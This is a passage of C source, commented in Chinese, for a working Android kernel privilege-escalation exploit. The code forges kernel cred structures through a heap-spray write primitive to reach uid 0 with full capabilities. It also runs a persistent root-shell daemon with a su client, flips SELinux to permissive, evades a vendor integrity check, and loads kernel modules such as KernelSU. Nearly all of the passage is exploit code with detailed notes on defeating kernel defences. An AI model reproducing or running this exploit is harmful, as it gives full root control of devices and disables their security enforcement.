		p[1].events = POLLIN;
		p[1].revents = 0;
		rc = poll(p, 2, -1);
		if (rc < 0) {
			if (errno == EINTR)
				continue;
			return;
		}
		if (p[0].revents & (POLLIN | POLLHUP | POLLERR)) {
			ssize_t n = read(a, buf, sizeof buf);

			if (n <= 0)
				return;
			if (fd_wr(b, buf, (size_t)n))
				return;
		}
		if (p[1].revents & (POLLIN | POLLHUP | POLLERR)) {
			ssize_t n = read(b, buf, sizeof buf);

			if (n <= 0)
				return;
			if (fd_wr(a, buf, (size_t)n))
				return;
		}
	}
}

/*
 * 每个连接在一个 fork 出来的子进程里处理：
 *   "P"         ping（父进程探活），回 OK 就关
 *   "Q"        让 daemon 自杀（客户端是 uid 2000，杀不了 uid 0）
 *   "-"        交互式 /system/bin/sh（带 pty）
 *   "c <cmd>"  /system/bin/sh -c <cmd>
 * 子进程继承 daemon 的 cred，所以跑起来就是 uid 0。
 */
static void rootd_child(int c)
{
	static char *envp[] = {
		(char *) "PATH=/sbin:/system/sbin:/system/bin:/system/xbin",
		(char *) "HOME=/",
		(char *) "USER=root",
		(char *) "TERM=xterm-256color",
		(char *) "PS1=# ",
		NULL
	};
	char req[1024];
	size_t used = 0;
	ssize_t n;

	while (used + 1 < sizeof req) {
		n = read(c, req + used, 1);
		if (n <= 0)
			break;
		if (req[used] == '\n')
			break;
		used++;
	}
	req[used] = '\0';

	if (req[0] == 'Q') {
		pid_t pp = getppid();

		(void) fd_wr(c, "OK\n", 3);
		close(c);
		if (pp > 1)
			(void) kill(pp, SIGTERM);
		_exit(0);
	}
	if (req[0] == 'P') {
		(void) fd_wr(c, "OK\n", 3);
		close(c);
		_exit(0);
	}
	(void) fd_wr(c, "OK\n", 3);

	if (req[0] == 'c' && req[1] == ' ') {
		char *av[] = { (char *) "/system/bin/sh", (char *) "-c",
			       req + 2, NULL };

		/* dup2 只在这个分支做：交互式分支还要拿 c 去 relay */
		if (dup2(c, 0) < 0 || dup2(c, 1) < 0 || dup2(c, 2) < 0) {
			close(c);
			_exit(126);
		}
		if (c > 2)
			close(c);
		execve(av[0], av, envp);
		_exit(127);
	}

	/* 交互式：必须给 pty，否则没有提示符/行编辑/作业控制 */
	{
		char slave[64];
		int m = open_pty(slave, sizeof slave);
		pid_t p;

		if (m < 0) {
			dprintf(c, "open_pty errno=%d\n", errno);
			_exit(126);
		}
		p = fork();
		if (p == 0) {
			char *av[] = { (char *) "/system/bin/sh", NULL };
			int s;

			(void) setsid();
			s = open(slave, O_RDWR);
			if (s < 0)
				_exit(126);
			(void) ioctl(s, TIOCSCTTY, 0);
			(void) dup2(s, 0);
			(void) dup2(s, 1);
			(void) dup2(s, 2);
			if (s > 2)
				close(s);
			close(m);
			close(c);
			execve(av[0], av, envp);
			_exit(127);
		}
		if (p < 0) {
			close(m);
			_exit(126);
		}
		relay_two(c, m);
		close(m);
		(void) kill(p, SIGHUP);
		_exit(0);
	}
}

/* 在 holder 进程里跑，【不返回】。也不 exec（见上面⑤） */
static void rootd_run(void)
{
	struct sockaddr_un a;
	socklen_t alen;
	int lfd;

	(void) prctl(PR_SET_NAME, "pd2304rootd", 0, 0, 0);
	(void) setsid();
	(void) chdir("/");
	/*
	 * 【关键】继承来的 fd>2 不能 close，只能设 FD_CLOEXEC：
	 *   - 它们里面就有 g_pool 的 socket。cred->user 指向的那一页就在
	 *     这些 socket 的接收队列里，一 close 就没人引用 → 页回收 → UAF。
	 *     holder 是 fork 出来的，本来就拿着同一批 socket，所以只要不关，
	 *     daemon 自己就钉住了那一页。
	 *   - 设 CLOEXEC 是为了不把它们漏给 exec 出来的 sh（否则用户的每个
	 *     root shell 都多几百个 fd，而且容易忘）。
	 * 注意 fd 0/1/2 里的 adb pty 必须真的丢掉（下面的 dup2 会 close 旧 fd），
	 * 否则 adb 会一直等到这一端释放。
	 */
	{
		long mx = sysconf(_SC_OPEN_MAX);

		if (mx < 0 || mx > 65536)
			mx = 65536;
		for (int fd = 3; fd < (int)mx; fd++) {
			if (fcntl(fd, F_GETFD) < 0)
				continue;
			(void) fcntl(fd, F_SETFD, FD_CLOEXEC);
		}
	}
	{
		int nul = open("/dev/null", O_RDWR);

		if (nul >= 0) {
			(void) dup2(nul, 0);
			(void) dup2(nul, 1);
			(void) dup2(nul, 2);
			if (nul > 2)
				close(nul);
		}
	}
	(void) signal(SIGPIPE, SIG_IGN);
	(void) signal(SIGHUP, SIG_IGN);
	/* SIG_IGN 对孩子意味着自动回收，不留僵尸；我们从不看子进程状态 */
	(void) signal(SIGCHLD, SIG_IGN);

	lfd = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (lfd < 0)
		_exit(60);
	alen = rootd_addr(&a);
	if (bind(lfd, (struct sockaddr *)&a, alen)) {
		/* 常见原因：已经有一个 daemon 在跑（EADDRINUSE） */
		_exit(61);
	}
	if (listen(lfd, 8))
		_exit(62);

	for (;;) {
		struct ucred cr;
		socklen_t clen = sizeof cr;
		pid_t p;
		int c = accept(lfd, NULL, NULL);

		if (c < 0) {
			if (errno == EINTR)
				continue;
			usleep(100000);
			continue;
		}
		memset(&cr, 0, sizeof cr);
		if (getsockopt(c, SOL_SOCKET, SO_PEERCRED, &cr, &clen)) {
			close(c);
			continue;
		}
		/* 只接受 uid 0 / 2000(shell)：否则设备上任何 App 都能拿到 root */
		if (cr.uid != 0 && cr.uid != 2000) {
			(void) fd_wr(c, "DENY\n", 5);
			close(c);
			continue;
		}
		p = fork();
		if (p == 0) {
			close(lfd);
			rootd_child(c);
			_exit(127);
		}
		close(c);
	}
}

/* 探活：连上发 P，等 OK。父进程用它判断“daemon 起来了没有” */
static int rootd_probe(void)
{
	struct sockaddr_un a;
	socklen_t alen = rootd_addr(&a);
	char b[8];
	int fd = socket(AF_UNIX, SOCK_STREAM, 0);
	int ok = 0;

	if (fd < 0)
		return 0;
	if (connect(fd, (struct sockaddr *)&a, alen) == 0 &&
	    fd_wr(fd, "P\n", 2) == 0) {
		struct pollfd p = { .fd = fd, .events = POLLIN };

		if (poll(&p, 1, 800) > 0 &&
		    read(fd, b, sizeof b) == 3 && !memcmp(b, "OK\n", 3))
			ok = 1;
	}
	close(fd);
	return ok;
}

/* su 客户端：su [-c "cmd"]；不带命令就是交互式 */
static int rootd_client(int argc, char **argv)
{
	struct sockaddr_un a;
	socklen_t alen = rootd_addr(&a);
	char req[1024], ack[8];
	int fd, first = 0;
	size_t l;

	fd = socket(AF_UNIX, SOCK_STREAM, 0);
	if (fd < 0) {
		logf("[-] socket: errno=%d\n", errno);
		return 1;
	}
	if (connect(fd, (struct sockaddr *)&a, alen)) {
		logf("[-] 连不上 abstract:%s errno=%d\n", ROOTD_NAME, errno);
		logf("[-] daemon 没在跑？先执行：\n");
		logf("      /data/local/tmp/pd2304plant root "
		     "--creds uid,euid,fsuid,bset,user --post rootd\n");
		close(fd);
		return 1;
	}

	if (argc > 0 && !strcmp(argv[0], "-c"))
		first = 1;
	if (argc > first) {
		size_t need = 2;
		int i;

		for (i = first; i < argc; i++)
			need += strlen(argv[i]) + 1;
		if (need >= sizeof req) {
			logf("[-] 命令太长\n");
			close(fd);
			return 1;
		}
		snprintf(req, sizeof req, "c");
		for (i = first; i < argc; i++) {
			l = strlen(req);
			snprintf(req + l, sizeof req - l, " %s", argv[i]);
		}
	} else {
		snprintf(req, sizeof req, "-");
	}
	l = strlen(req);
	req[l] = '\n';
	req[l + 1] = '\0';

	if (fd_wr(fd, req, strlen(req))) {
		logf("[-] 写请求失败 errno=%d\n", errno);
		close(fd);
		return 1;
	}
	memset(ack, 0, sizeof ack);
	if (read(fd, ack, sizeof ack - 1) <= 0) {
		logf("[-] daemon 无响应\n");
		close(fd);
		return 1;
	}
	if (strncmp(ack, "OK", 2)) {
		logf("[-] daemon 拒绝：%.16s\n", ack);
		close(fd);
		return 1;
	}

	/* stdin <-> socket 双向转发 */
	{
		char buf[8192];
		int in_open = 1;

		for (;;) {
			struct pollfd p[2];

			p[0].fd = 0;
			p[0].events = in_open ? POLLIN : 0;
			p[0].revents = 0;
			p[1].fd = fd;
			p[1].events = POLLIN;
			p[1].revents = 0;
			if (poll(p, 2, -1) < 0) {
				if (errno == EINTR)
					continue;
				break;
			}
			if (p[1].revents & (POLLIN | POLLHUP | POLLERR)) {
				ssize_t n = read(fd, buf, sizeof buf);

				if (n <= 0)
					break;
				if (fd_wr(1, buf, (size_t)n))
					break;
			}
			if (in_open && (p[0].revents & (POLLIN | POLLHUP))) {
				ssize_t n = read(0, buf, sizeof buf);

				if (n <= 0) {
					in_open = 0;
					(void) shutdown(fd, SHUT_WR);
				} else if (fd_wr(fd, buf, (size_t)n)) {
					break;
				}
			}
		}
	}
	close(fd);
	return 0;
}

static int rootd_stop(void)
{
	struct sockaddr_un a;
	socklen_t alen = rootd_addr(&a);
	char ack[8];
	int fd = socket(AF_UNIX, SOCK_STREAM, 0);

	if (fd < 0)
		return 1;
	if (connect(fd, (struct sockaddr *)&a, alen)) {
		logf("[rootd-stop] daemon 未在运行（connect errno=%d）\n", errno);
		close(fd);
		return 1;
	}
	if (fd_wr(fd, "Q\n", 2)) {
		close(fd);
		return 1;
	}
	/* 带超时读 ack：没有 accept 者的死 socket 上裸 read 会永久阻塞 */
	{
		struct pollfd p = { .fd = fd, .events = POLLIN };

		if (poll(&p, 1, 1500) > 0)
			(void) read(fd, ack, sizeof ack - 1);
	}
	close(fd);
	usleep(300000);
	if (rootd_probe())
		logf("[rootd-stop] [!] 还活着\n");
	else
		logf("[rootd-stop] 已确认退出\n");
	return 0;
}

/*
 * ============ root：一行命令 -> permissive + FULLCAP 的 root shell ============
 *
 * 对标 miro-cve-2026-98260（docs/02-cleanup.md §6）：
 *   ① pd2304plant root                 -> 假 cred + rootd + shell
 *   ② （要 KSU 就）在 shell 里跑 ksud late-load
 *   ③ pd2304plant clean                -> 停 rootd + 清 tracefs/文件/SELinux
 *
 * 与旧 root（4~5 发逐字段写）的关系：
 *   旧路一个字没动，只是它现在叫 `root <选项>`（只要后面跟了参数就走旧路）。
 *   这个新路只在 `root` 后面【没有参数】时生效——是你只要的那一行。
 *
 * 为什么用 fake（mode 2）而不是逐字段写：
 *   uid/euid/fsuid/bset/user 五发各自的命中率乘起来太低；fake 是一发整块
 *   覆盖，且 cred->user = 真 root_user、user_ns = 真 init_user_ns，
 *   所以 vr 判据②（user->uid == cred->uid）直接成立，exec 不会被杀。
 *
 * 页的生命周期（这是“能 clean”的全部原因）：
 *   parent(sockets) -> holder(继承) -> worker(继承) -> rootd
 *   holder 先退、parent 后退，但 rootd 一直握着 -> 页存活
 *   clean 发 "Q" -> daemon 自己杀自己 -> 页回 buddy，此时无任何引用 -> 安全
 */
static int root_flow(unsigned char *raw)
{
	int rc;

	/*
	 * 先查有没有旧 daemon。这一步不能省：
	 * 若 abstract 名字已被占，新 worker 的 bind 会 EADDRINUSE，
	 * 而 rootd_probe() 会连上【旧】的那个——它的页可能早就没了。
	 */
	if (rootd_probe()) {
		logf("[!] 已经有一个 rootd 在跑（abstract:%s）\n", ROOTD_NAME);
		logf("[!] 那是上次的残留。先收它，别复用它：\n");
		logf("[!]   adb shell /data/local/tmp/pd2304plant clean\n");
		logf("[!] 收不掉就 adb reboot。\n");
		return 3;
	}

	g_post = P_ROOTD;
	g_post_given = 1;
	g_fake_md = 2;		/* 整块假 cred 盖在受害 node 上（已实测） */

	logf("=== root：假 cred -> 真 cred -> rootd -> shell ===\n");
	logf("[*] ① fake cred 盖上 holder 的 task->cred\n");
	logf("[*] ② holder fork worker，setresuid(0,0,0) 让内核 memcpy 出真 cred\n");
	logf("[*] ③ worker 不 exec，直接变 rootd\n");
	logf("[*] ④ holder 交页自退；本进程不 park，改当 su 客户端\n\n");

	rc = fake_mode(raw);
	if (rc)
		return rc;

	if (!rootd_probe()) {
		int ok = 0;

		/*
		 * 等一会儿：holder 在 fork(worker) 后只睡 300ms 就退，而 worker
		 * 要跑完 FD_CLOEXEC 循环 + bind 才监听。首次 probe 很可能早于 bind。
		 */
		for (int i = 0; i < 20 && !ok; i++) {
			usleep(150000);
			ok = rootd_probe();
		}
		if (!ok) {
			logf("[-] rootd 没在监听（abstract:%s）\n", ROOTD_NAME);
			logf("[-] 查一下：ps -A -o PID,PPID,NAME | grep '[p]d2304'\n");
			logf("[-] 常见原因：daemon bind 失败\n");
			return 1;
		}
	}

	logf("\n[+] rootd 已就绪：uid=0 + FULLCAP，SELinux=permissive\n");
	logf("[+] 下面就是 root shell。退出后本进程正常结束，rootd 继续常驻。\n");
	logf("[+] 清理：pd2304plant clean\n\n");

	return rootd_client(0, NULL);
}

/*
 * 钉页进程：只管握着从父进程继承来的 socket fd，并盯着 daemon 的存活。
 * 为什么需要它：cred->user 指向喷洒页里的假 user_struct，那一页在
 * socket 缓冲里。父进程退出后必须还有进程持着这些 fd，否则页被回收，
 * 之后 shell 里任何 current_user() 路径都是 UAF。
 * daemon 一死就没意义了（cred 跟着消失），所以这时它也退出。
 */
static pid_t spawn_pinner(pid_t daemon_pid)
{
	pid_t p = fork();

	if (p != 0)
		return p;
	{
		char pth[32];
		int nul;

		(void) setsid();
		(void) signal(SIGHUP, SIG_IGN);
		(void) signal(SIGPIPE, SIG_IGN);
		(void) prctl(PR_SET_NAME, "pd2304pin", 0, 0, 0);
		nul = open("/dev/null", O_RDWR);
		if (nul >= 0) {
			(void) dup2(nul, 0);
			(void) dup2(nul, 1);
			(void) dup2(nul, 2);
			if (nul > 2)
				close(nul);
		}
		snprintf(pth, sizeof pth, "/proc/%d", (int)daemon_pid);
		for (;;) {
			if (access(pth, F_OK) != 0)
				_exit(0);
			sleep(1);
		}
	}
}

/*
 * 幂等裁剪：把“已经是目标值”的阶段从计划里去掉。
 * 判据只来自 /proc/self/status（零成本、零风险）。
 * 返回 1 表示所有目标字段都已满足（调用方可以跳过整个植入）。
 *
 * 为什么有用：重跑时 cred 已经被前面的运行改过一部分（比如 uid 已 0、
 * euid 还是 2000），把已满足的字段剔掉后，本次只需打真正差的那几发；
 * 不必把已经改成0的位再改一遍，也就少了几次可能失败的窗口。
 *
 * 注意：user 阶段没有可读判据（/proc 里看不到 cred->user），永不跳过。
 */
static int creds_prune_done(void)
{
	int u[4];
	unsigned long long bnd = 0;
	unsigned int drop = 0;

	if (!g_creds_mask)
		return 0;
	if (read_my_ids(u, &bnd))
		return 0;
	if ((g_creds_mask & CR_UID) && u[0] == 0)
		drop |= CR_UID;
	if ((g_creds_mask & CR_EUID) && u[1] == 0)
		drop |= CR_EUID;
	if ((g_creds_mask & CR_SUID) && u[2] == 0)
		drop |= CR_SUID;
	if ((g_creds_mask & CR_FSUID) && u[3] == 0)
		drop |= CR_FSUID;
	if ((g_creds_mask & CR_BSET) && bnd == 0)
		drop |= CR_BSET;
	if (!drop) {
		logf("[*] 只读检查 Uid=%d %d %d %d CapBnd=%#llx -> 没有可跳过的阶段\n",
		     u[0], u[1], u[2], u[3], bnd);
		return 0;
	}
	g_creds_mask &= ~drop;
	logf("[*] 只读检查 Uid=%d %d %d %d CapBnd=%#llx -> 跳过 mask %#x，"
	     "剩余 %#x\n", u[0], u[1], u[2], u[3], bnd, drop, g_creds_mask);
	if (!g_creds_mask) {
		logf("[+] 所有目标字段都已是目标值：不需要再植入\n");
		return 1;
	}
	return 0;
}

/* ============================ main ============================ */

/*
 * ================== credonly：只做一发整块 cred 替换 ==================
 *
 * 这是用户 2026-11-30 提的隔离测试：【不跑前面三发改 uid，只打一发】。
 *
 * 它做的事和 `fake` / `--creds cred` 完全一样：
 *   在喷洒页 page+0x1f00 放一整块假 cred
 *     uid/euid/suid/fsuid = 0
 *     cap_inh/permitted/effective/bset/ambient = FULLCAP (0x1ffffffffff)
 *     security = 页内假 task_security_struct（sid = kernel）
 *   然后一发把 *(task+0x798) = page+0x1f00
 *
 * 所以【一发就能拿到 uid 0 + 满 caps】，确实不需要前面三发。
 *
 * 【但是：这条路在 PD2304 上实测 5/5 死在 reap。】
 * 三个结构性原因（不是调参能解决的）：
 *   ① 只写了 task->cred，没写 task->real_cred
 *        -> 任何 execve/setresuid 进 commit_creds()
 *           的 BUG_ON(task->cred != old) 直接 BUG
 *        -> 所以本命令强制 post=exit，不 exec
 *   ② task+0x798 是全程序唯一没有 /proc 回读判据的写入点
 *        -> 地址错了也看不出来
 *   ③ rb_erase 的 __rb_change_child 会把 target 写进 pc+0x08
 *        -> pc 落在 cred 里时 gid|suid 变垃圾
 *
 * 所以它的定位是【取证】，不是【能用】：
 *   单发 = 最干净的现场；写完不 exec = 把死因锁在 rb_erase 一处。
 *   跑之前先确认 pstore 可读，跑完立刻抓 console-ramoops。
 */
static int credonly_mode(unsigned char *raw)
{
	unsigned long long cred = 0, task = 0;
	pid_t H = -1;
	int go_fd = -1, st_fd = -1;
	struct plant_res r;
	int u[4];
	unsigned long long eff = 0, prm = 0, bnd = 0;

	if (!getenv("PD2304_CREDPTR")) {
		logf("[!] credonly 已封：在本原语下它是【数学上做不到】，不是调参问题。\n");
		logf("[!]   见源码里 g_uroot_pc 上方那段【法则】。一句说清：\n");
		logf("[!]   写进 target 的值只能是 pc，而 pc 必须让 rb_next(node) 返回 NULL，\n");
		logf("[!]   也就是 pc 只能取 0 或 node 自己。要 task->cred 指向假 cred，\n");
		logf("[!]   pc 就得等于假 cred 的地址，而那一定 != node -> rb_leftmost 被写成\n");
		logf("[!]   垃圾指针 -> 100%% 死在 reap。假 cred 放 node 上也不行：\n");
		logf("[!]   cred->uid 读到的是指针高 32 位 = 0xffffff80。\n");
		logf("[!]   真要复现取证： PD2304_CREDPTR=1 credonly\n");
		return 2;
	}
	logf("=== credonly: 单发整块 cred 替换===\n");
	logf("[!] 已知：本机 5/5 死在 reap 的 rb_erase。下面是取证，不是能用版。\n");
	logf("[!] 跑前先确认： adb shell ls /sys/fs/pstore/\n");
	logf("[!] 死了之后： cat /sys/fs/pstore/console-ramoops-0 | tail -150\n");
	logf("    CRED_REQ=%#x CRED_ALLOC=%#x\n", (unsigned) CRED_REQ,
	     (unsigned) CRED_ALLOC);

	if (!g_base)
		g_base = calibrate_base(raw);
	prefill_timers(PREFILL_TIMERS);
	g_leak_mode = "root";
	cred = leak_cred(raw, &H, &go_fd, &st_fd, &task);
	if (!cred) {
		logf("[-] leak 失败，连 cred 地址都没拿到，不发任何写\n");
		return 1;
	}
	logf("[+] holder=%d cred=%#llx task=%#llx\n", (int) H, cred, task);
	logf("[+] 假 cred 将放在喷洒页 page+%#x，tsec 在 +%#x\n",
	     (unsigned) M4_PTR_OFF, (unsigned) (M4_PTR_OFF + M4_TSEC_OFF));
	logf("[+] 写入点 = task+%#llx = %#llx\n", OFF_TASK_CRED,
	     task + OFF_TASK_CRED);

	/* 假 cred 必须活过本进程，所以不 drain */
	g_hold_pages = 1;
	/*
	 * 注意顺序：holder 此刻还阻塞在 pipe 上，先打这一发，再发 'Q'。
	 * 这样 holder#1 报告里的 uid 读到的就是写完之后的 current_cred。
	 */
	memset(&r, 0, sizeof(r));
	logf("\n--- 单发：task->cred = 页内假 cred ---\n");
	if (stage_write(task + OFF_TASK_CRED, 4, "credonly", raw, 1, &r) != 0) {
		logf("[-] miss：树没被污染，但那个僵尸节点仍在树上，\n");
		logf("[-] 现在 kill 它就会在 rb_erase 上死。本进程原地挂住。\n");
		logf("[!] 收尾只能 adb reboot\n");
		for (;;)
			pause();
	}

	logf("[+] rb_erase + waitpid 都活着回来了\n");

	/* 让 holder 自己报一次 uid（它读的是 current->cred，也就是被我们换的那个） */
	if (go_fd >= 0) {
		if (write(go_fd, "Q", 1) != 1)
			logf("[!] 唤醒 holder 失败\n");
		close(go_fd);
		go_fd = -1;
	}
	if (st_fd >= 0) {
		struct child_report rep;

		if (read_st_stage(st_fd, &rep, 5000, 1) == 0)
			logf("[c] holder 自报: uid=%d euid=%d\n",
			     rep.uid, rep.euid);
		else
			logf("[-] 没收到 holder#1 报告\n");
		close(st_fd);
		st_fd = -1;
	}

	/*
	 * 【关键解读】/proc/<pid>/status 读的是 real_cred，不是 cred：
	 *     __task_cred(task) = rcu_dereference((task)->real_cred)
	 * 而我们只改了 task->cred（+0x798），real_cred 还指着原来那块。
	 * 所以：
	 *   自报 uid = 0   而  /proc 仍是 2000
	 *   => 恰好证明“指针被换掉、real_cred 没跟上”—— 也就是下面 [c] 说的隐患。
	 */
	if (H > 0) {
		char pst = '?';

		if (read_proc_state(H, u, &pst) == 0) {
			if (read_proc_caps(H, &eff, &prm, &bnd) != 0)
				eff = prm = bnd = 0;
			logf("[c] /proc/%d/status: Uid %d %d %d %d  "
			     "State=%c  CapBnd=%#llx\n", (int) H, u[0], u[1], u[2],
			     u[3], pst, bnd);
			logf("[c]   这里显示 2000 是【正常】的：它读的是 real_cred。\n");
			logf("[c]   如果上面自报是 0 而这里是 2000，指向关系就已经不一致了。\n");
		} else {
			logf("[-] /proc/%d/status 已经读不到\n", (int) H);
		}
	}
	logf("\n[c] 判据：holder 自报 uid=0 => *(task+0x798) 真的被换成了页内假 cred。\n");
	logf("[c] 但这不代表能用：real_cred 还是旧的，\n");
	logf("[c]   它一旦 execve 就会在 commit_creds 的 BUG_ON(task->cred != old) 上 BUG。\n");
	logf("\n[!] 本进程必须继续活着。\n");
	logf("[!] 结束只能 adb reboot；不要 kill 本进程，也不要让 holder 退出。\n");
	for (;;)
		pause();
	return 0;
}

int main(int argc, char **argv)
{
	unsigned char *raw;

	setvbuf(stdout, NULL, _IONBF, 0);
	signal(SIGPIPE, SIG_IGN);

	if (argc > 1 && !strcmp(argv[1], "wait"))
		return wait_child_main(argc > 2 ? argv[2] : "shell");
	/* execve 之后新映像的 argv[0] 是空串：立刻退出，这就是"僵尸"来源 */
	if (argv[0] && argv[0][0] == '\0')
		_exit(42);

	/*
	 * PJA110 SELinux-only build: the only permitted operation is "sel", which
	 * flips selinux_state.enforcing to 0 and verifies it via
	 * /sys/fs/selinux/enforce. Every other entry point (cred forging, rootd,
	 * ksud staging, clean, ...) is compiled out of the reachable flow on
	 * purpose. "wait" is kept because the zombie child re-execs with an empty
	 * argv[0] and the plant machinery uses it.
	 */
	{
		int sel_ok = 0;

		for (int i = 1; i < argc; i++)
			if (!strcmp(argv[i], "sel") || !strcmp(argv[i], "wait"))
				sel_ok = 1;
		if (!sel_ok) {
			fprintf(stderr,
				"selinux-only build; usage: %s [--page-alloc-id N] [-t OFF] sel\n",
				argv[0]);
			return 2;
		}
	}

	/*
	 * rootd 的两个入口要放在参数解析之前：
	 * 客户端后面的 argv 是用户命令，不能被本程序的 --xxx 选项扫到。
	 */
	if (argc > 1 && !strcmp(argv[1], "su"))
		return rootd_client(argc - 2, argv + 2);
	if (argc > 1 && !strcmp(argv[1], "rootd-stop"))
		return rootd_stop();
	/*
	 * clean：恢复【内核全局】痕迹。必须也放在 --xxx 解析之前 —— 子参数
	 * keep-selinux 不是本程序的全局开关，不能被后面那个“无参开关单独
	 * 扫一遍”的循环当成未知项。
	 */
	if (argc > 1 && !strcmp(argv[1], "clean"))
		return run_clean(argc - 2, argv + 2);

	/*
	 * 三个便捷入口（2026-11-30 定稿；2026-12-01 修正：恢复含 user 的原值）
	 *
	 * 【上一轮为什么被杀，以及为什么这三个入口原本是能成功的】
	 *
	 * vr.ko 的判据②（sub_19FC）是：
	 *     cred->user->uid == cred->uid
	 *
	 * 所以"改 cred 字段"本身没问题，问题出在【execve 时会触发判据】：
	 *   execve -> prepare_bprm_creds -> prepare_creds（复制当前 cred）
	 *          -> install_exec_creds -> commit_creds -> vr 钩子
	 *
	 * 于是：
	 *   只打 uid,euid,fsuid（上一轮的默认 3 发）
	 *       cred->uid = 0，但 cred->user 仍指向真实的 user_struct（uid=2000）
	 *       2000 != 0  ->  FATAL  ->  SIGKILL(9)     ← 上一轮就是这样死的
	 *
	 *   打 uid,euid,fsuid,user（下面三个入口的 cred）
	 *       cred->user = 页内假 user_struct，它的 uid @ +0x50 读作 0
	 *       0 == 0     ->  放行  ->  exec 成功        ← 这才是能拿到 shell 的那条路
	 *
	 * 页内假 user_struct 由 mode 3（build_payload_usernode）构造：
	 *   pc   = node = page + 264k + 0x78   （写进 cred->user 的值）
	 *   +0x18 之后全 0 ⇒ user->uid(+0x50) = 0
	 *   __count(+0x00) = node 低 32 位（≥0x78，free_uid 递减不到 0）
	 *
	 * 代价（必须说清）：cred->user 指向我们喷洒的那一页，所以
	 *   - 父进程必须一直握着 socket（g_hold_pages / spawn_pinner），
	 *   - shell 里 fork/exec 出的子孙进程也依赖同一页存活。
	 * 这就是"本进程停在这里陪着它"那两行的真实作用。
	 *
	 * 【caps 那一支为什么不打 bset】
	 *   cap_bprm_creds_from_file() 在 euid==0 时做
	 *       permitted = cap_bset | permitted
	 *   而 adb shell 的 permitted 是 0 ⇒ 结果就是 bset 的内容。
	 *   本机 bset 默认 0x1ffffffffff（41 位全 1），所以 exec 后 CapEff 也是满的。
	 *   判据③ `!(caps >> 41)` 对合法 caps 恒成立，不会因此被杀。
	 *
	 * 【shell 那一支为什么要打 bset=0】
	 *   它要的是"无 cap 的干净 uid=0"，用来验证 DAC 提权本身。
	 */
	if (argc > 1 && (!strcmp(argv[1], "shell") || !strcmp(argv[1], "caps") ||
			 !strcmp(argv[1], "rootd"))) {
		g_post = !strcmp(argv[1], "rootd") ? P_ROOTD : P_SHELL;
		g_creds_mask = CR_UID | CR_EUID | CR_FSUID | CR_USER;
		/*
		 * 不再写 cap_bset。两个理由：
		 *   1) 本机 CapBnd 实测只有 0x8000c0（日志里的 CapBnd），
		 *      即使 exec 时内核把 bset 并进 permitted，也只有 3 个无关位，
		 *      拿不到 CAP_DAC_OVERRIDE / CAP_SYS_ADMIN。
		 *   2) 它是一发零写（pc=0），零写会把 timerqueue 的 root
		 *      改成 target（见 build_payload_zero_all 注释）。
		 *      少一发就少一次污染。
		 */
		g_creds_given = 1;
		argv[1] = (char *) "root";
	}
	/*
	 * setid：两发拿到完整 0 0 0 0
	 *
	 * 为什么两发就够（以前认为 setresuid 必死，那是 user 还没打的时候）：
	 *   vr 判据比的是【commit 之后新 cred 的 uid 与 user->uid】：
	 *       v2 = cred->uid;
	 *       if (v2 && cred->euid) return 0;      // 两个都非 0 -> 放行
	 *       if (cred->user->uid == v2 && ...) return 0;
	 *
	 *   --creds uid,user 之后： cred->uid=0，cred->user->uid=0
	 *   此时 holder 调 setresuid(0,0,0)：
	 *       新 cred: uid=0 euid=0 suid=0，fsuid 跟随 euid = 0
	 *       判据: v2=0 -> 走到第二句 -> 0 == 0 -> 放行
	 *   所以 setresuid 不再是被杀的那一步，反而是一次合法的“补齐”。
	 *
	 *   它也不需要 CAP_SETUID：三个新值都在 {uid,euid,suid}={0,2000,2000} 里。
	 *
	 * 代价：2 发 => 成功率约 0.6^2，比 4 发的 0.6^4 高 3 倍。
	 */
	if (argc > 1 && !strcmp(argv[1], "setid")) {
		g_post = P_SETID;
		g_creds_mask = CR_UID | CR_USER;
		g_creds_given = 1;
		argv[1] = (char *) "root";
	}
	/*
	 * dacroot：两发拿到 euid=0/fsuid=0 的 shell，完全不碰 user 那一发
	 *
	 * 为什么不会吃 vr：--creds euid,fsuid 不写 uid，所以
	 *       cred->uid = 2000 == user->uid = 2000  -> 判据①本来就成立，
	 *   而 cred->euid=0 使 `if (v2 && cred->euid) return 0` 也不生效，
	 *   直接进第二句且成立 -> execve 放行。
	 *
	 * 好处：不用 user 那一发 => 不依赖喷洒页存活，shell 可以活过父进程。
	 * 代价：id 显示 uid=2000（euid=0），拿不到 uid=0 的显示。
	 */
	if (argc > 1 && !strcmp(argv[1], "dacroot")) {
		g_post = P_SHELL;
		g_creds_mask = CR_EUID | CR_FSUID;
		g_creds_given = 1;
		argv[1] = (char *) "root";
	}
	/*
	 * capready：一发把 CAP_SYS_MODULE 塞进真 cred 的 cap_effective
	 *
	 * 这是【拿 caps】的入口，不是拿 uid 的入口。设计理由见 CR_CAPEFF 那段：
	 *   - 不 exec、不 setresuid => vr 的 commit_creds 钩子根本不会跑
	 *   - cap_capable() 只看 cap_effective，CapBnd 拦不住系统调用
	 *   - 写入值 node 的高 32 位 = 0xffffffXX ⇒ 位 8..31 确定全置位
	 *     （含 CAP_SYS_MODULE(16) / CAP_SYS_ADMIN(21)）
	 *
	 * 一发就能回读验证：/proc/<holder>/status 的 CapEff 应出现 bit16。
	 */
	if (argc > 1 && !strcmp(argv[1], "capready")) {
		g_creds_mask = CR_CAPEFF;
		g_creds_given = 1;
		if (!g_post_given)
			g_post = P_EXIT;
		argv[1] = (char *) "root";
	}
	/*
	 * insmod：一键式加载 .ko（1 发）
	 *
	 *   pd2304plant insmod /data/local/tmp/kernelsu.ko
	 *   pd2304plant insmod /data/local/tmp/kernelsu.ko --with-sel
	 *
	 * 只打 capeff 一发（已验证可用）。不碰 uid：may_init_module()
	 * 只查 capable(CAP_SYS_MODULE)，不看 uid。
	 */
	if (argc > 1 && !strcmp(argv[1], "insmod")) {
		g_creds_mask = CR_CAPEFF;
		g_creds_given = 1;
		g_post = P_INSMOD;
		g_post_given = 1;
		if (argc > 2 && argv[2][0] != '-')
			g_ko_path = argv[2];
		else
			g_ko_path = "/data/local/tmp/kernelsu.ko";
		/* 默认就跑 ksud late-load；要换就 --then <cmd>，--then "" 表示不跑 */
		if (!g_then_cmd)
			g_then_cmd = KSUD_LATE_LOAD;
		argv[1] = (char *) "root";
	}
	/*
	 * ============ fakeshell：【一条命令】假 cred → 带满 caps 的 root shell ============
	 *
	 *   adb shell /data/local/tmp/pd2304plant fakeshell
	 *
	 * 做的事只有一发（不算 holder 自己的 setresuid）：
	 *   mode 2 把整块假 cred（uid/euid/fsuid 填得下、FULLCAP×5、
